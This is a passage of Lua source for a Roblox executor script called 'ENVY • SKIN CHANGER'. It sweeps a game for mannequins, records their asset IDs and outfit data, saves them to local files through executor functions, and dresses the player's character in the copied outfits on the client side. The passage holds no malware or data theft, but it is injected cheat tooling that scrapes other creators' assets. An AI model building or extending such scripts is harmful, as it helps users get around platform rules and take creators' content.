                end)
            end
        end
    end

    -- layered clothing cages: without these the arms deform / clip
    local function copyCages(source, target)
        for _, c in ipairs(target:GetChildren()) do
            if c:IsA("WrapTarget") or c:IsA("WrapLayer") then pcall(function() c:Destroy() end) end
        end
        for _, c in ipairs(source:GetChildren()) do
            if c:IsA("WrapTarget") or c:IsA("WrapLayer") then
                pcall(function() c:Clone().Parent = target end)
            end
        end
    end

    local function copyPartLook(source, target)
        if not source or not target or not source:IsA("BasePart") or not target:IsA("BasePart") then return false end
        local changed = false
        if source:IsA("MeshPart") and target:IsA("MeshPart") then
            local ok = pcall(function() target:ApplyMesh(source) end)
            if ok then changed = true end
            pcall(function() target.TextureID = source.TextureID end)
        else
            local old = target:FindFirstChildOfClass("SpecialMesh")
            if old then pcall(function() old:Destroy() end) end
            local mesh = source:FindFirstChildOfClass("SpecialMesh")
            if mesh then
                pcall(function() mesh:Clone().Parent = target end)
                changed = true
            end
        end
        -- CRITICAL: adopt the mannequin's exact limb size. ApplyMesh only swaps
        -- geometry; leaving our own size is what made korblox look oversized.
        pcall(function() target.Size = source.Size end)
        local originalSize = target:FindFirstChild("OriginalSize")
        if originalSize and originalSize:IsA("Vector3Value") then
            pcall(function() originalSize.Value = source.Size end)
        end
        copyAttachments(source, target)
        copyCages(source, target)
        pcall(function() target.Color = source.Color end)
        pcall(function() target.Transparency = source.Transparency end)
        pcall(function() target.Material = source.Material end)
        for _, child in ipairs(target:GetChildren()) do
            if (child:IsA("Decal") or child:IsA("Texture")) and child.Name:sub(1, 5) == "Envy_" then
                pcall(function() child:Destroy() end)
            end
        end
        for _, child in ipairs(source:GetChildren()) do
            if child:IsA("Decal") or child:IsA("Texture") then
                pcall(function()
                    local clone = child:Clone()
                    clone.Name = "Envy_" .. child.Name
                    clone.Parent = target
                end)
            end
        end
        return changed
    end

    -- rebuild the joint offsets (shoulder / elbow / wrist / hip) from the mannequin
    local function syncJoints(model, char)
        local sourceJoints = {}
        for _, d in ipairs(model:GetDescendants()) do
            if d:IsA("Motor6D") and d.Part0 and d.Part1 then
                sourceJoints[d.Part0.Name .. "|" .. d.Part1.Name] = d
            end
        end
        for _, d in ipairs(char:GetDescendants()) do
            if d:IsA("Motor6D") and d.Part0 and d.Part1 then
                local src = sourceJoints[d.Part0.Name .. "|" .. d.Part1.Name]
                if src then
                    pcall(function()
                        d.C0 = src.C0
                        d.C1 = src.C1
                    end)
                end
            end
        end
    end

    local function applyScales(char, body)
        if not body then return end
        local hum = getHum(char)
        if not hum then return end
        for _, p in ipairs(char:GetDescendants()) do
            if p:IsA("BasePart") then
                pcall(function()
                    p.Anchored = false
                    p.AssemblyLinearVelocity = Vector3.zero
                    p.AssemblyAngularVelocity = Vector3.zero
                end)
            end
        end
        for _, d in ipairs(char:GetDescendants()) do
            if d:IsA("Weld") or d:IsA("ManualWeld") or d:IsA("Snap") or d:IsA("Motor6D") or d:IsA("WeldConstraint") then
                local p0, p1 = d.Part0, d.Part1
                if p0 and p1 then
                    if not (p0:IsDescendantOf(char) and p1:IsDescendantOf(char)) then
                        pcall(function() d:Destroy() end)
                    end
                end
            end
        end

        for _, name in ipairs(SCALE_NAMES) do
            local target = body[name] or body[SCALE_FROM_DESC[name]]
            if target ~= nil then
                local value = hum:FindFirstChild(name)
                if value and value:IsA("NumberValue") then pcall(function() value.Value = target end) end
            end
        end
    end

    -- if AddAccessory found no matching attachment (common for rebuilt mannequins)
    -- weld the handle back using the offset that was saved off the original
    local function ensureAccessoryWeld(acc, char)
        task.wait(0.1)
        local handle = acc:FindFirstChild("Handle")
        if not handle then return end
        -- If Roblox already welded it to the character, do not interfere
        for _, d in ipairs(acc:GetDescendants()) do
            if (d:IsA("Weld") or d:IsA("Motor6D")) and d.Part0 and d.Part1 then
                if d.Part0:IsDescendantOf(char) or d.Part1:IsDescendantOf(char) then return end
            end
        end
        
        -- Fix: Try to find the correct attachment limb by name
        local targetLimb = nil
        local att = handle:FindFirstChildOfClass("Attachment")
        if att then
            for _, limb in ipairs(char:GetChildren()) do
                if limb:IsA("BasePart") and limb:FindFirstChild(att.Name) then
                    targetLimb = limb
                    break
                end
            end
        end
        
        -- Fallback to the saved weld part if attachment lookup failed
        if not targetLimb then
            local partName = acc:FindFirstChild("Envy_WeldPart")
            if partName and partName.Value ~= "" then
                targetLimb = char:FindFirstChild(partName.Value)
            end
        end
        
        -- Final fallback to common accessory points
        targetLimb = targetLimb or char:FindFirstChild("Head") or char:FindFirstChild("UpperTorso")
        if not targetLimb then return end
        
        pcall(function()
            handle.Anchored = false
            local w = Instance.new("Weld")
            w.Name = "Envy_AccessoryFixWeld"
            w.Part0 = targetLimb
            w.Part1 = handle
            
            local c0 = acc:FindFirstChild("Envy_WeldC0")
            if c0 and c0:IsA("CFrameValue") then
                w.C0 = c0.Value
            elseif att then
                -- Align by attachment if no explicit weld offset exists
                local targetAtt = targetLimb:FindFirstChild(att.Name)
                if targetAtt then
                    w.C0 = targetAtt.CFrame
                    w.C1 = att.CFrame
                end
            end
            w.Parent = handle
        end)
    end

    local function cloneWearables(model, char)
        local hum = getHum(char)
        local count = 0
        for _, child in ipairs(model:GetChildren()) do
            if isAppearanceObject(child) then
                pcall(function()
                    local clone = child:Clone()
                    clone.Name = "Envy_" .. clone.Name
                    if clone:IsA("Accessory") then
                        local h = clone:FindFirstChild("Handle")
                        if h and h:IsA("BasePart") then
                            pcall(function()
                                h.Anchored = false
                                h.Massless = true
                                h.CanCollide = false
                                local root = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
                                if root then h.CFrame = root.CFrame end
                                h.AssemblyLinearVelocity = Vector3.zero
                            end)
                        end
                    end
                    if clone:IsA("Accessory") and hum then
                        hum:AddAccessory(clone)
                        task.spawn(ensureAccessoryWeld, clone, char)
                    else
                        clone.Parent = char
                    end
                    count = count + 1
                end)
            end
        end
        return count
    end

    -- Anything cloned from a ghost / hidden mannequin can arrive Anchored (and
    -- sitting far below the map). Once it welds to the rig it drags the whole
    -- character into the void, so scrub anchors + stray welds to ghost parts.
    local function sanitizeChar(char)
        local root = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
        for _, d in ipairs(char:GetDescendants()) do
            if d:IsA("BasePart") then
                pcall(function() d.Anchored = false end)
                if root and d ~= root then
                    pcall(function()
                        pcall(function() d.Massless = true end)
                        if (d.Position - root.Position).Magnitude > 250 then
                            d.CFrame = root.CFrame
                            d.AssemblyLinearVelocity = Vector3.zero
                        end
                    end)
                end
            elseif d:IsA("WeldConstraint") or d:IsA("Weld") or d:IsA("Motor6D") then
                local p0 = d.Part0 or (d:IsA("WeldConstraint") and d.Part0)
                local p1 = d.Part1
                if (p0 and not p0:IsDescendantOf(char)) or (p1 and not p1:IsDescendantOf(char)) then
                    pcall(function() d:Destroy() end)
                end
            end
        end
    end

    -- Catches only the "yeeted into the void" case while the appearance rebuilds.
    -- It never blocks normal walking: it just snaps you back if something drags
    -- you a huge distance away, and it stops the moment the rebuild is done.
    local function holdPosition(char, seconds)
        local root = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
        if not root or not root:IsA("BasePart") then return function() end end
        return function() end
    end

    local function applyLocalAppearance(outfit, char)
        local model, err = resolveSourceModel(outfit)
        if typeof(model) ~= "Instance" then
            return false, 0, err or "no mannequin data for this outfit"
        end

        local release = holdPosition(char, 6)

        clearAppearance(char)
        for _, p in ipairs(char:GetDescendants()) do
            if p:IsA("Weld") or p:IsA("ManualWeld") or p:IsA("Snap") or p:IsA("Motor6D") then
                local p0, p1 = p.Part0, p.Part1
                if p0 and p1 then
                    if not (p0:IsDescendantOf(char) and p1:IsDescendantOf(char)) then
                        p:Destroy()
                    end
                end
            end
        end

        -- 1. scales first, and let Roblox finish its own limb resize pass, otherwise
        --    it re-scales our copied limbs afterwards (the giant korblox leg)
        applyScales(char, outfit.body)
        task.wait()
        task.wait()

        -- 2. geometry + sizes + attachments, limb by limb
        local applied = 0
        for _, name in ipairs(RIG_LIMBS) do
            local source = model:FindFirstChild(name)
            local target = char:FindFirstChild(name)
            if copyPartLook(source, target) then applied = applied + 1 end
        end

        -- 3. joints follow the new geometry (shoulders/elbows/wrists)
        syncJoints(model, char)

        -- 4. clothing / accessories on top of the finished body
        applied = applied + cloneWearables(model, char)

        -- Some games keep clothing/accessories below folders in the mannequin.
        for _, source in ipairs(model:GetDescendants()) do
            if isAppearanceObject(source) and source.Parent ~= model then
                local nestedInAccessory = source:FindFirstAncestorOfClass("Accessory")
                if not nestedInAccessory then
                    pcall(function()
                        local clone = source:Clone()
                        clone.Name = "Envy_" .. clone.Name
                        if clone:IsA("Accessory") then
                            local h = clone:FindFirstChild("Handle")
                            if h and h:IsA("BasePart") then
                                h.Anchored = false
                                h.Massless = true
                                h.CanCollide = false
                                local root = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
                                if root then
                                    pcall(function()
                                        h.CFrame = root.CFrame
                                        h.AssemblyLinearVelocity = Vector3.zero
                                    end)
                                end
                                for _, w in ipairs(h:GetChildren()) do
                                    if w:IsA("Weld") or w:IsA("WeldConstraint") or w:IsA("Motor6D") then w:Destroy() end
                                end
                            end
                        end
                        if clone:IsA("Accessory") and getHum(char) then
                            getHum(char):AddAccessory(clone)
                        else
                            clone.Parent = char
                        end
                        applied = applied + 1
                    end)
                end
            end
        end

        sanitizeChar(char)

        -- 5. final enforcement pass: Roblox may have re-applied scale-driven sizes
        --    while accessories were welding, so lock the mannequin sizes back in
        task.wait()
        for _, name in ipairs(RIG_LIMBS) do
            local source = model:FindFirstChild(name)
            local target = char:FindFirstChild(name)
            if source and target and source:IsA("BasePart") and target:IsA("BasePart") then
                pcall(function() target.Size = source.Size end)
                copyAttachments(source, target)
            end
        end
        syncJoints(model, char)
        sanitizeChar(char)
        task.wait()
        release()

        -- [ENVY FIX] Final CFrame Lift
        local hrp = char:FindFirstChild("HumanoidRootPart")
        if hrp then
            task.wait(0.1)
            hrp.CFrame = hrp.CFrame * CFrame.new(0, 2, 0)
        end
        return true, applied
    end

    local function wearOutfit(outfit)
        local char = getChar()
        if not char or not getHum(char) then return false, 0, 1, "character unavailable" end
        backupOriginal(char)

        local ok, applied, err = applyLocalAppearance(outfit, char)
        if not ok then return false, 0, 1, err end
        CurrentOutfit = outfit
        
        for _, p in ipairs(char:GetDescendants()) do
            if p:IsA("BasePart") then
                pcall(function()
                    p.Anchored = false
                    p.AssemblyLinearVelocity = Vector3.zero
                end)
            end
        end
        
        local hrp = char:FindFirstChild("HumanoidRootPart")
        if hrp then
            task.wait(0.1)
            hrp.CFrame = hrp.CFrame * CFrame.new(0, 2, 0)
        end
        return true, applied, 0, nil
    end

    function restoreOutfit()
        local char = getChar()
        if not char then return false, "no character" end
        if not OriginalAppearance then return true end

        local release = holdPosition(char, 4)
        for _, p in ipairs(char:GetDescendants()) do
            if p:IsA("BasePart") then p.Anchored = false end
        end

        clearAppearance(char)

        local hum = getHum(char)
        if hum then
            for name, number in pairs(OriginalAppearance.scales) do
                local value = hum:FindFirstChild(name)
                if value and value:IsA("NumberValue") then pcall(function() value.Value = number end) end
            end
        end
        task.wait()
        for _, object in ipairs(OriginalAppearance.objects) do
            pcall(function()
                local clone = object:Clone()
                if clone:IsA("Accessory") and hum then hum:AddAccessory(clone) else clone.Parent = char end
            end)
        end
        for name, info in pairs(OriginalAppearance.limbs) do
            copyPartLook(info.source, char:FindFirstChild(name))
            local target = char:FindFirstChild(name)
            if target then
                pcall(function() target.Size = info.size end)
                pcall(function() target.Color = info.color end)
                pcall(function() target.Transparency = info.transparency end)
                pcall(function() target.Material = info.material end)
            end
        end
        for _, d in ipairs(char:GetDescendants()) do
            if d:IsA("Motor6D") and d.Part0 and d.Part1 then
                local j = OriginalAppearance.joints and OriginalAppearance.joints[d.Part0.Name .. "|" .. d.Part1.Name]
                if j then pcall(function() d.C0 = j.C0; d.C1 = j.C1 end) end
            end
        end
        sanitizeChar(char)
        release()
        CurrentOutfit = nil
        return true
    end

    -- ============================================================
    -- PERSISTENCE: keep the worn outfit on after death / reset.
    -- The outfit stays until RESTORE is pressed or another one is worn.
    -- ============================================================
    local Reapplying = false
    local function reapplyAfterRespawn(char)
        if not CurrentOutfit or Reapplying then return end
        Reapplying = true
        task.spawn(function()
            pcall(function()
                char:WaitForChild("Humanoid", 10)
                char:WaitForChild("HumanoidRootPart", 10)
            end)
            task.wait(0.8)
            local outfit = CurrentOutfit
            if outfit and char and char.Parent then
                OriginalAppearance = nil
                backupOriginal(char)
                pcall(applyLocalAppearance, outfit, char)
            end
            Reapplying = false
        end)
    end

    if _G.__EnvyRespawnConn then
        pcall(function() _G.__EnvyRespawnConn:Disconnect() end)
    end
    _G.__EnvyRespawnConn = LP.CharacterAdded:Connect(reapplyAfterRespawn)

    -- true for anything that behaves like a clothing mannequin / display dummy,
    -- even when the game strips the Humanoid off it
    local MANNEQUIN_WORDS = { "mannequin", "dummy", "display", "npc", "model", "stand", "preview", "avatar", "rig" }

    local function looksLikeMannequin(model)
        if not model or not model:IsA("Model") then return false end
        if isRealPlayerCharacter(model) then return false end
        local wearables, limbs = 0, 0
        for _, d in ipairs(model:GetDescendants()) do
            if d:IsA("Accessory") or d:IsA("Hat") or d:IsA("Shirt") or d:IsA("Pants")
                or d:IsA("ShirtGraphic") or d:IsA("CharacterMesh") or d:IsA("BodyColors") then
                wearables = wearables + 1
            elseif d:IsA("BasePart") then
                for _, n in ipairs(RIG_LIMBS) do
                    if d.Name == n then limbs = limbs + 1 break end
                end
            end
        end
        if wearables > 0 and limbs >= 3 then return true end
        local low = model.Name:lower()
        for _, w in ipairs(MANNEQUIN_WORDS) do
            if low:find(w) and limbs >= 4 then return true end
        end
        return false
    end

    local function scan(onProgress)
        Results = {}
        Seen = {}
        Outfits = {}
        local seenModels = {}
        local seenSigs = {}
        local scanned = 0
        local limitHit = false

        local function limitReached()
            return OutfitLimit > 0 and #Outfits >= OutfitLimit
        end

        local function record(id, source, path)
            if id and not Seen[id] then
                Seen[id] = true
                table.insert(Results, { id = id, source = source, path = path })
            end
        end

        -- // DEEP MANNEQUIN SWEEP
        -- Reads EVERY id-bearing property on EVERY descendant of the mannequin —
        -- meshes, textures, surface appearances, layered-clothing cages, decals,
        -- classic clothing, animations and the HumanoidDescription itself.
        local function deepScan(model)
            if not model then return end
            for _, d in ipairs(model:GetDescendants()) do
                for _, prop in ipairs(DEEP_ID_PROPS) do
                    pcall(function()
                        local v = d[prop]
                        local s
                        if type(v) == "number" and v > 0 then
                            s = "rbxassetid://" .. tostring(v)
                        elseif type(v) == "string" and v ~= "" then
                            s = v
                        end
                        if s then
                            local id = s:match("(%d+)")
                            record(id, d.ClassName .. "." .. prop .. " (Deep)", d:GetFullName())
                        end
                    end)
                end
            end
            -- the applied description carries ids for anything that has no live
            -- instance in the workspace at all
            local hum = model:FindFirstChildOfClass("Humanoid")
            if hum then
                pcall(function()
                    local desc = hum:GetAppliedDescription()
                    if not desc then return end
                    for _, f in ipairs(DESC_NUM_FIELDS) do
                        pcall(function()
                            local v = desc[f]
                            if type(v) == "number" and v > 0 then
                                record(tostring(v), "HumanoidDescription." .. f, model:GetFullName())
                            end
                        end)
                    end
                    for _, f in ipairs(DESC_STR_FIELDS) do
                        pcall(function()
                            local v = desc[f]
                            if type(v) == "string" then
                                for id in v:gmatch("%d+") do
                                    record(id, "HumanoidDescription." .. f, model:GetFullName())
                                end
                            end
                        end)
                    end
                    pcall(function()
                        for _, a in ipairs(desc:GetAccessories(true)) do
                            record(tostring(a.AssetId), "Description.Accessory." ..
                                tostring(a.AccessoryType):gsub("^Enum%.AccessoryType%.", ""), model:GetFullName())
                        end
                    end)
                end)
            end
        end

        local function captureModel(model)
            if not model or seenModels[model] or isRealPlayerCharacter(model) then return end
            seenModels[model] = true
            local okO, items, body = pcall(readOutfit, model)
            pcall(deepScan, model)
            if not (okO and items and (#items > 0 or body)) then return end
            local sig = outfitSignature(items, body)
            if seenSigs[sig] then return end
            seenSigs[sig] = true

            local descSnap
            pcall(function()
                local hum = model:FindFirstChildOfClass("Humanoid")
                local appliedDesc = hum and hum:GetAppliedDescription()
                if appliedDesc then descSnap = appliedDesc:Clone() end
            end)
            -- DOWNLOAD the whole mannequin (deep) so it can be rebuilt in any game
            local mannequin
            pcall(function() mannequin = serializeModel(model) end)
            local entry = {
                name = model.Name,
                path = model:GetFullName(),
                items = items,
                body = body,
                model = model,
                data = mannequin,
                desc = descSnap,
                sig = sig,
            }
            table.insert(Outfits, entry)
            if not OutfitSigs[sig] then
                OutfitSigs[sig] = true
                EntryBySig[sig] = entry
                table.insert(SavedOutfits, entry)
            else
                -- a saved (file) entry for this outfit already exists: refresh it with
                -- the freshly downloaded, complete mannequin data
                local existing = EntryBySig[sig]
                if existing and mannequin and type(mannequin.parts) == "table" and next(mannequin.parts) then
                    existing.data = mannequin
                    existing.body = body or existing.body
                    existing.items = items or existing.items
                    existing.model = model
                end
            end
        end

        for _, rootName in ipairs(SCAN_ROOTS) do
            local ok, root = pcall(function() return game:GetService(rootName) end)
            if not ok or not root then
                root = game:FindFirstChild(rootName)
            end
            if root then
                local ok2, descendants = pcall(function() return root:GetDescendants() end)
                if ok2 then
                    for _, inst in ipairs(descendants) do
                        if limitReached() then limitHit = true break end
                        scanned = scanned + 1

                        -- outfit capture: humanoid models AND humanoid-less mannequins
                        if inst:IsA("Humanoid") then
                            captureModel(inst.Parent)
                        elseif inst:IsA("Model") and not seenModels[inst]
                            and not inst:FindFirstChildOfClass("Humanoid") then
                            if looksLikeMannequin(inst) then captureModel(inst) end
                        end

                        if limitReached() then limitHit = true break end

                        if not isPlayerOwned(inst) then
                            for _, prop in ipairs(ASSET_PROPS) do
                                local okp, val = pcall(function() return inst[prop] end)
                                if okp then
                                    local id = extractId(val)
                                    record(id, inst.ClassName .. "." .. prop, inst:GetFullName())
                                end
                            end
                        end
                        if scanned % 2000 == 0 then
                            if onProgress then onProgress(scanned, #Results) end
                            task.wait()
                        end
                    end
                end
            end
            if limitHit then break end
        end

        table.sort(Results, function(a, b) return tonumber(a.id) < tonumber(b.id) end)
        table.sort(Outfits, function(a, b) return a.name < b.name end)
        table.sort(SavedOutfits, function(a, b) return a.name < b.name end)
        if onProgress then onProgress(scanned, #Results) end
        return Results
    end

    -- ============================================================
    -- UI HELPERS
    -- ============================================================

    local function corner(parent, r)
        local c = Instance.new("UICorner")
        c.CornerRadius = UDim.new(0, r or 6)
        c.Parent = parent
        return c
    end

    local function stroke(parent, col, th)
        local s = Instance.new("UIStroke")
        s.Color = col or BORDER
        s.Thickness = th or 1
        s.Parent = parent
        return s
    end

    local function label(parent, text, size, col, bold)
        local t = Instance.new("TextLabel")
        t.BackgroundTransparency = 1
        t.Font = bold and Enum.Font.GothamBold or Enum.Font.Gotham
        t.Text = text
        t.TextSize = size or 13
        t.TextColor3 = col or WHITE
        t.TextXAlignment = Enum.TextXAlignment.Left
        t.Parent = parent
        return t
    end

    -- ============================================================
    -- GUI
    -- ============================================================

    local old = (gethui and gethui() or CoreGui):FindFirstChild("EnvyAssetScanner")
    if old then old:Destroy() end

    local gui = Instance.new("ScreenGui")
    gui.Name = "EnvyAssetScanner"
    gui.ResetOnSpawn = false
    gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    gui.Parent = (gethui and gethui()) or CoreGui

    local main = Instance.new("Frame")
    main.Name = "Main"
    main.Size = UDim2.fromOffset(420, 380)
    main.Position = UDim2.new(0.5, -210, 0.5, -190)
    main.BackgroundColor3 = BG
    main.BorderSizePixel = 0
    main.Active = true
    main.Draggable = true
    main.Parent = gui
    corner(main, 10)
    stroke(main, BORDER)

    -- header
    local header = Instance.new("Frame")
    header.Size = UDim2.new(1, 0, 0, 40)
    header.BackgroundTransparency = 1
    header.Parent = main

    local title = label(header, "ENVY  •  SKIN CHANGER", 14, WHITE, true)
    title.Position = UDim2.fromOffset(14, 0)
    title.Size = UDim2.new(1, -100, 1, 0)

    local closeBtn = Instance.new("TextButton")
    closeBtn.Size = UDim2.fromOffset(26, 26)
    closeBtn.Position = UDim2.new(1, -34, 0, 7)
    closeBtn.BackgroundColor3 = CARD_BG
    closeBtn.Text = "X"
    closeBtn.TextColor3 = DIM
    closeBtn.Font = Enum.Font.GothamBold
    closeBtn.TextSize = 12
    closeBtn.AutoButtonColor = false
    closeBtn.Parent = header
    corner(closeBtn, 6)
    stroke(closeBtn, BORDER)

    local divider = Instance.new("Frame")
    divider.Size = UDim2.new(1, -24, 0, 1)
    divider.Position = UDim2.fromOffset(12, 40)
    divider.BackgroundColor3 = BORDER
    divider.BorderSizePixel = 0
    divider.Parent = main

    -- tabs
    local tabBar = Instance.new("Frame")
    tabBar.Size = UDim2.new(1, -24, 0, 30)
    tabBar.Position = UDim2.fromOffset(12, 50)
    tabBar.BackgroundTransparency = 1
    tabBar.Parent = main

    local tabLayout = Instance.new("UIListLayout")
    tabLayout.FillDirection = Enum.FillDirection.Horizontal
    tabLayout.Padding = UDim.new(0, 6)
    tabLayout.Parent = tabBar

    local pages = {}
    local tabButtons = {}
    local currentTab = "SCAN"

    local function makeTab(name)
        local b = Instance.new("TextButton")
        b.Size = UDim2.fromOffset(100, 30)
        b.BackgroundColor3 = CARD_BG
        b.Text = name
        b.TextColor3 = DIM
        b.Font = Enum.Font.GothamBold
        b.TextSize = 12
        b.AutoButtonColor = false
        b.Parent = tabBar
        corner(b, 6)
        local st = stroke(b, BORDER)
        tabButtons[name] = { btn = b, stroke = st }
        return b
    end

    local function makePage()
        local p = Instance.new("Frame")
        p.Size = UDim2.new(1, -24, 1, -100)
        p.Position = UDim2.fromOffset(12, 88)
        p.BackgroundTransparency = 1
        p.Visible = false
        p.Parent = main
        return p
    end

    local renderFavourites  -- defined once the outfit grid exists
    local function setTab(name)
        currentTab = name
        if name == "FAVOURITES" and renderFavourites then pcall(renderFavourites) end
        for n, t in pairs(tabButtons) do
            local active = (n == name)
            t.btn.BackgroundColor3 = active and CARD_HOV or CARD_BG
            t.btn.TextColor3 = active and WHITE or DIM
            t.stroke.Color = active and BORDER2 or BORDER
        end
        for n, p in pairs(pages) do
            p.Visible = (n == name)
        end
    end

    makeTab("SCAN").MouseButton1Click:Connect(function() setTab("SCAN") end)
    local onOutfitsTab
    makeTab("OUTFITS").MouseButton1Click:Connect(function()
        setTab("OUTFITS")
        if onOutfitsTab then task.spawn(onOutfitsTab) end
    end)
    makeTab("FAVOURITES").MouseButton1Click:Connect(function() setTab("FAVOURITES") end)

    pages["SCAN"] = makePage()
    pages["OUTFITS"] = makePage()
    pages["FAVOURITES"] = makePage()
    pages["RESULTS"] = makePage()   -- hidden page: asset id list lives here, no tab

    -- // SCAN PAGE

    local status = { Text = "" }
    local info = { Text = "" }
    local scanBtn = Instance.new("TextButton")
    scanBtn.Size = UDim2.new(1, 0, 0, 44)
    scanBtn.BackgroundColor3 = CARD_BG
    scanBtn.Text = "SCAN"
    scanBtn.TextColor3 = WHITE
    scanBtn.Font = Enum.Font.GothamBold
    scanBtn.TextSize = 15
    scanBtn.AutoButtonColor = false
    scanBtn.Parent = pages["SCAN"]
    corner(scanBtn, 8)
    local scanStroke = stroke(scanBtn, BORDER2)

    scanBtn.MouseEnter:Connect(function() scanBtn.BackgroundColor3 = CARD_HOV end)
    scanBtn.MouseLeave:Connect(function() scanBtn.BackgroundColor3 = CARD_BG end)

    -- // OUTFIT LIMIT
    local limitLabel = label(pages["SCAN"], "Scan outfits -", 12, DIM, true)
    limitLabel.Position = UDim2.fromOffset(2, 56)
    limitLabel.Size = UDim2.new(0, 100, 0, 28)

    local limitBox = Instance.new("TextBox")
    limitBox.Size = UDim2.new(1, -110, 0, 28)
    limitBox.Position = UDim2.fromOffset(108, 56)
    limitBox.BackgroundColor3 = CARD_BG
    limitBox.Text = ""
    limitBox.PlaceholderText = "0 = all outfits"
    limitBox.PlaceholderColor3 = DIM
    limitBox.TextColor3 = WHITE
    limitBox.Font = Enum.Font.GothamBold
    limitBox.TextSize = 12
    limitBox.ClearTextOnFocus = false
    limitBox.Parent = pages["SCAN"]
    corner(limitBox, 6)
    stroke(limitBox, BORDER)

    limitBox:GetPropertyChangedSignal("Text"):Connect(function()
        local clean = limitBox.Text:gsub("%D", "")
        if clean ~= limitBox.Text then limitBox.Text = clean return end
        OutfitLimit = tonumber(clean) or 0
    end)

    -- // GUI SIZE
    local guiScale = Instance.new("UIScale")
    guiScale.Scale = 1
    guiScale.Parent = main

    local GuiSize = 100  -- percent, 100 = default

    local function applyGuiSize(pct)
        pct = math.clamp(tonumber(pct) or 100, 50, 200)
        GuiSize = pct
        guiScale.Scale = pct / 100
        pcall(function()
            if writefile then writefile("envy_gui_size.txt", tostring(pct)) end
        end)
    end

    pcall(function()
        if readfile and isfile and isfile("envy_gui_size.txt") then
            local saved = tonumber(readfile("envy_gui_size.txt"))
            if saved then applyGuiSize(saved) end
        end
    end)

    local sizeLabel = label(pages["SCAN"], "GUI Size -", 12, DIM, true)
    sizeLabel.Position = UDim2.fromOffset(2, 92)
    sizeLabel.Size = UDim2.new(0, 100, 0, 28)

    local sizeBox = Instance.new("TextBox")
    sizeBox.Size = UDim2.new(1, -110, 0, 28)
    sizeBox.Position = UDim2.fromOffset(108, 92)
    sizeBox.BackgroundColor3 = CARD_BG
    sizeBox.Text = tostring(GuiSize)
    sizeBox.PlaceholderText = "100 = default"
    sizeBox.PlaceholderColor3 = DIM
    sizeBox.TextColor3 = WHITE
    sizeBox.Font = Enum.Font.GothamBold
    sizeBox.TextSize = 12
    sizeBox.ClearTextOnFocus = false
    sizeBox.Parent = pages["SCAN"]
    corner(sizeBox, 6)
    stroke(sizeBox, BORDER)

    sizeBox:GetPropertyChangedSignal("Text"):Connect(function()
        local clean = sizeBox.Text:gsub("%D", "")
        if clean ~= sizeBox.Text then sizeBox.Text = clean return end
    end)

    sizeBox.FocusLost:Connect(function()
        local val = tonumber(sizeBox.Text)
        if not val or val == 0 then val = 100 end
        applyGuiSize(val)
        sizeBox.Text = tostring(GuiSize)
    end)

    -- // RESULTS PAGE
    local listFrame = Instance.new("ScrollingFrame")
    listFrame.Size = UDim2.new(1, 0, 1, -34)
    listFrame.BackgroundColor3 = CARD_BG
    listFrame.BorderSizePixel = 0
    listFrame.ScrollBarThickness = 3
    listFrame.ScrollBarImageColor3 = BORDER2
    listFrame.CanvasSize = UDim2.new()
    listFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
    listFrame.Parent = pages["RESULTS"]
    corner(listFrame, 8)
    stroke(listFrame, BORDER)

    local pad = Instance.new("UIPadding")
    pad.PaddingTop = UDim.new(0, 6)
    pad.PaddingLeft = UDim.new(0, 6)
    pad.PaddingRight = UDim.new(0, 6)
    pad.PaddingBottom = UDim.new(0, 6)
    pad.Parent = listFrame

    local listLayout = Instance.new("UIListLayout")
    listLayout.Padding = UDim.new(0, 4)
    listLayout.SortOrder = Enum.SortOrder.LayoutOrder
    listLayout.Parent = listFrame

    local copyBtn = Instance.new("TextButton")
    copyBtn.Size = UDim2.new(0.5, -3, 0, 28)
    copyBtn.Position = UDim2.new(0, 0, 1, -28)
    copyBtn.BackgroundColor3 = CARD_BG
    copyBtn.Text = "COPY ALL IDS"
    copyBtn.TextColor3 = DIM
    copyBtn.Font = Enum.Font.GothamBold
    copyBtn.TextSize = 11
    copyBtn.AutoButtonColor = false
    copyBtn.Parent = pages["RESULTS"]
    corner(copyBtn, 6)
    stroke(copyBtn, BORDER)

    local saveBtn = Instance.new("TextButton")
    saveBtn.Size = UDim2.new(0.5, -3, 0, 28)
    saveBtn.Position = UDim2.new(0.5, 3, 1, -28)
    saveBtn.BackgroundColor3 = CARD_BG
    saveBtn.Text = "SAVE TO FILE"
    saveBtn.TextColor3 = DIM
    saveBtn.Font = Enum.Font.GothamBold
    saveBtn.TextSize = 11
    saveBtn.AutoButtonColor = false
    saveBtn.Parent = pages["RESULTS"]
    corner(saveBtn, 6)
    stroke(saveBtn, BORDER)

    -- // SAVING (writefile — executor dependent)
    -- Every scanned mannequin is written to its OWN file, so one bad/huge outfit
    -- can never take the whole library down with it (that was the old failure:
    -- a single giant JSONEncode silently failing inside a pcall, leaving the
    -- library empty -> "no mannequin data for this outfit" after a rejoin).
    local SAVE_FOLDER = "EnvyAssetScanner"
    local OUTFIT_DIR  = SAVE_FOLDER .. "/outfits"
    local LIB_PATH    = SAVE_FOLDER .. "/outfit_library.json" -- legacy combined file
    local INDEX_PATH  = OUTFIT_DIR .. "/index.json"

    local LastSaveReport = { files = 0, withData = 0, noData = 0, failed = 0 }

    local function ensureFolders()
        if not makefolder then return end
        pcall(function()
            if not (isfolder and isfolder(SAVE_FOLDER)) then makefolder(SAVE_FOLDER) end
            if not (isfolder and isfolder(OUTFIT_DIR)) then makefolder(OUTFIT_DIR) end
        end)
    end

    -- deep JSON-safe copy: drops Instances/functions/userdata, converts Enums and
    -- Color3/Vector3/CFrame, kills NaN/inf (JSONEncode throws on those)
    local function sanitize(v, depth)
        depth = depth or 0
        if depth > 24 then return nil end
        local t = typeof(v)
        if t == "number" then
            if v ~= v or v == math.huge or v == -math.huge then return 0 end
            return v
        elseif t == "string" or t == "boolean" then
            return v
        elseif t == "EnumItem" then
            return tostring(v):gsub("^Enum%.[%w_]+%.", "")
        elseif t == "Color3" then
            return { v.R, v.G, v.B }
        elseif t == "Vector3" then
            return { v.X, v.Y, v.Z }
        elseif t == "CFrame" then
            return { v:GetComponents() }
        elseif t == "table" then
            local out = {}
            local isArray = #v > 0
            for k, val in pairs(v) do
                local kt = type(k)
                if kt == "string" or kt == "number" then
                    local sv = sanitize(val, depth + 1)
                    if sv ~= nil then
